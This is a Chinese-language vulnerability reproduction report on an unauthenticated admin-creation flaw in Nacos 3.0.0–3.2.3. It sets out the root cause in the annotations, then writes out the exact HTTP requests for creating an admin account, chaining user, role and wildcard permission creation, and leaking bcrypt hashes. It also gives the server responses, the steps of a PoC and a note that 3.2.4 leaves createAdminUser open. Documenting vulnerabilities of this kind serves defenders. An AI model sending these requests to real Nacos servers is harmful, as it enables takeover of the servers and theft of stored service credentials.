# Nacos 未授权管理员账号创建漏洞 (QVD-2026-59388) 本地复现

- 报告日期: 2026-08-28
- 复现版本: Nacos 3.2.3 (standalone + Derby)
- 复现结论: **漏洞确认, 未授权状态下可创建管理员权限账号并完全接管**
- 修复验证: 3.2.4 部分修复 (createAdminUser 仍存在漏洞)

---

## 1. 漏洞概述

| 项目 | 内容 |
|---|---|
| 漏洞名称 | Nacos 权限绕过漏洞 |
| 漏洞编号 | QVD-2026-59388 |
| 影响版本 | 3.0.0 <= Nacos <= 3.2.3 |
| 公开时间 | 2026-08-27 |
| CVSS 3.1 | 9.8 |
| 威胁类型 | 代码执行 (权限绕过 -> 服务端接管) |
| 利用条件 | 无需任何凭证, 仅需网络可达 |

**危害描述**: 攻击者可在未授权状态下创建管理员账户, 完全接管 Nacos 服务端, 窃取所有微服务配置信息(数据库连接串、API 密钥等敏感凭证), 修改配置导致业务中断, 创建后门账户持久化, 利用凭证横向移动。

---

## 2. 漏洞原理
### 2.1 根因: @Secured 注解缺少 apiType 参数

Nacos 3.x 中, `UserControllerV3` / `RoleControllerV3` / `PermissionControllerV3` 的鉴权注解存在缺陷:

```java
// nacos-3.2.3 .../controller/v3/UserControllerV3.java
@Secured(resource = AuthConstants.CONSOLE_RESOURCE_NAME_PREFIX + "users",
    action = ActionTypes.WRITE)          // <-- 缺少 apiType 参数!
@Since("3.0.0")
@PostMapping
public Result<String> createUser(...)
```

`@Secured` 注解的 `apiType` 默认值为 `ApiType.OPEN_API`:

```java
// Secured.java
ApiType apiType() default ApiType.OPEN_API;   // 默认是 OPEN_API, 不是 ADMIN_API/CONSOLE_API
```

### 2.2 鉴权作用域错配 (Filter 分流)

Nacos 3.x 按 apiType 将请求分流到不同鉴权过滤器:

| apiType | 过滤器 | 鉴权开关 | 默认值 |
|---|---|---|---|
| OPEN_API | AuthFilter | `nacos.core.auth.enabled` | **false (默认关!)** |
| ADMIN_API | AuthAdminFilter | `nacos.core.auth.admin.enabled` | true |
| CONSOLE_API | NacosConsoleAuthFilter | `nacos.core.auth.console.enabled` | true |

- 由于 `createUser` 等接口的 @Secured 缺 apiType -> 默认 OPEN_API
- OPEN_API 作用域的鉴权开关 `nacos.core.auth.enabled` 默认 false -> **AuthFilter 直接放行**
- 且 NacosConsoleAuthFilter 的 methodsCache 只扫描 `com.alibaba.nacos.console.controller` 包,
  扫不到 auth-plugin 模块的 controller -> 也拦不住

**结果**: 用户/角色/权限三个 V3 管理接口完全无鉴权, 任何匿名请求可直达业务逻辑。

### 2.3 createAdminUser 完全无 @Secured

```java
// UserControllerV3.java - 完全没有任何鉴权注解!
@Since("3.0.0")
@PostMapping("/admin")
public Result<User> createAdminUser(@RequestParam(required = false) String password) {
    ...
    if (iAuthenticationManager.ha
        inRole()) {   // 仅检查"系统是否已有 admin 角色"
        return Result.failure(HttpStatus.CONFLICT.value(), "have admin user cannot use it.", null);
    }
    String username = AuthConstants.DEFAULT_USER;   // "nacos"
    userDetailsService.createUser(username, password);
    roleService.addAdminRole(username);             // 绑定 ROLE_ADMIN 角色
    ...
}
```

- 该方法**没有任何 @Secured 注解** -> 过滤器链直接放行
- 内部检查 `hasGlobalAdminRole()` 只判断"系统里是否已存在 ROLE_ADMIN 角色", 不校验请求者身份
- **全新部署(无 admin 角色)时, 匿名可直接创建管理员并自定密码**

---

## 3. 复现环境

| 组件 | 配置 |
|---|---|
| 操作系统 | Windows 10 |
| 运行环境 | JRE 17 (Temurin) |
| Nacos 版本 | 3.2.3 (官方 release 包 nacos-server-3.2.3.tar.gz) |
| 启动模式 | standalone + 内嵌 Derby |
| Server API | http://127.0.0.1:8848/nacos |
| Console API | http://127.0.0.1:8080 |
| 部署方式 | 手动启动 (java -jar nacos-server.jar) |

---

## 4. 复现步骤与实测证据

### 4.1 面 1: createAdminUser 未授权创建管理员

**请求** (完全无认证头):
```
POST /nacos/v3/auth/user/admin?password=<自定密码>
```

**实测响应** (全新部署):
```json
200
{"code":0,"message":"success","data":{"username":"nacos","password":"Pwned@2026!"}}
```

**验证接管**:
```
POST /nacos/v3/auth/user/login  (username=nacos, password=Pwned@2026!)
-> 200 {"accessToken":"eyJhbG...","tokenTtl":18000,"globalAdmin":true,"username":"nacos"}
```

- 攻击者指定密码, 系统直接创建 `nacos` 管理员并绑定 ROLE_ADMIN
- 登录后 `globalAdmin: true`, 完全接管

### 4.2 面 2: 三步组合链注册任意名字管理员权限用户 (核心)

即使目标已有 admin 角色 (createAdminUser 返回 409), 仍可通过三个无鉴权接口组合:

```
① POST /nacos/v3/auth/user
   username=boss&password=Admin@123
   -> 200 {"code":0,"data":"create user ok!"}

② POST /nacos/v3/auth/role
   role=god&username=boss
   -> 200 {"code":0,"data":"add role ok!"}

③ POST /nacos/v3/auth/permission
   role=god&resource=*:*:*&action=r   (以及 action=w)
   -> 200 {"code":0,"data":"add permission ok!"}
```

**验证登录及权限**:
```
POST /nacos/v3/auth/user/login (boss/Admin@123)
-> 200 {accessToken, globalAdmin:false, username:"boss"}

GET /v3/console/cs/config/list  (带 token, console API 8080)
-> 200 {"code":0,"totalCount":0,...}      <- 可读配置

POST /v3/auth/user (带 token, 创建新用户)
-> 200 "create user ok!"                  <- 可管理用户

POST /v3/console/cs/config (带 token, 发布配置)
-> 400 参数错误 (非权限问题)              <- 写接口可达
```

结论: 自定义角色 + 全权限授权, 使该账号具备**完整管理员操作权限** (globalAdmin 标志为 false, 但实际管理能力等同)。

### 4.3 面 3: 未授权信息泄露 (任意状态)

```
GET /nacos/v3/auth/user/list?pageNo=1&pageSize=50&search=accurate
-> 200 {"code":0,"totalCount":N,"pageItems":[{username, password:"$2a$10$..."}]}
```
- 所有用户 bcrypt 哈希无鉴权泄露
- 可离线爆破 admin 密码 (已实测: 泄露哈希与真实密码校验命中)
- 角色/权限关系同样无鉴权可读

---

## 5. 攻击链总结

```
[全新部署场景]
未授权 POST /v3/auth/user/admin?password=xxx
    -> 创建 nacos 管理员 (绑定 ROLE_ADMIN)
    -> 登录 globalAdmin=true
    -> 读取全部微服务配置 (DB连接串/API密钥/Redis密码)
    -> 修改配置 / 创建后门账号 / 凭据横向移动

[已有 admin 场景 - 3.2.3]
createUser(任意名) + createRole(自定义角色) + createPermission(*:*:*)
    -> 注册管理员权限账号
    -> 或 泄露用户bcrypt -> 离线爆破 -> 登录真admin
```

---

## 6. 修复验证 (3.2.4 对照)

在 3.2.4 上执行相同请求:

| 接口 | 3.2.3 | 3.2.4 | 修复状态 |
|---|---|---|---|
| POST /v3/auth/user (createUser) | 200 无鉴权 | 403 access denied | ✅ 已修 |
| GET /v3/auth/user/list | 200 泄露 | 403 access denied | ✅ 已修 |
| POST /v3/auth/role | 200 无鉴权 | 403 access denied | ✅ 已修 |
| POST /v3/auth/permission | 200 无鉴权 | 403 access denied | ✅ 已修 |
| **POST /v3/auth/user/admin (createAdminUser)** | **200 创建管理员** | **200 创建管理员** | **❌ 未修复** |

**3.2.4 修复方式**: 给 createUser/deleteUser/getUserList 等 @Secured 补 `apiType = ApiType.ADMIN_API`, 使请求分流到 AuthAdminFilter (鉴权默认开启)。

**遗留问题**: `createAdminUser` 仍无任何 @Secured 注解, 全新部署场景 3.2.4 依旧可未授权创建管理员。官方仅修复了部分接口, 未彻底封堵。

---

## 7. 附: 复现 PoC

文件: `nacos_admin_reg.py` (未授权管理员注册, 单文件)

```
用法: python nacos_admin_reg.py <目标> [用户名] [密码]
      目标: http://IP:8848/nacos

流程:
[0] 前置检测: 确认目标是否为 Nacos 3.x 且漏洞面可达 (GET /v3/auth/user/list)
[1] 创建用户 (无鉴权)
[2] 创建角色并绑定 (无鉴权)
[3] 授权 *:*:* 全资源读写 (无鉴权)
[4] 登录验证
-> VULNERABLE: 未授权管理员注册成功
```
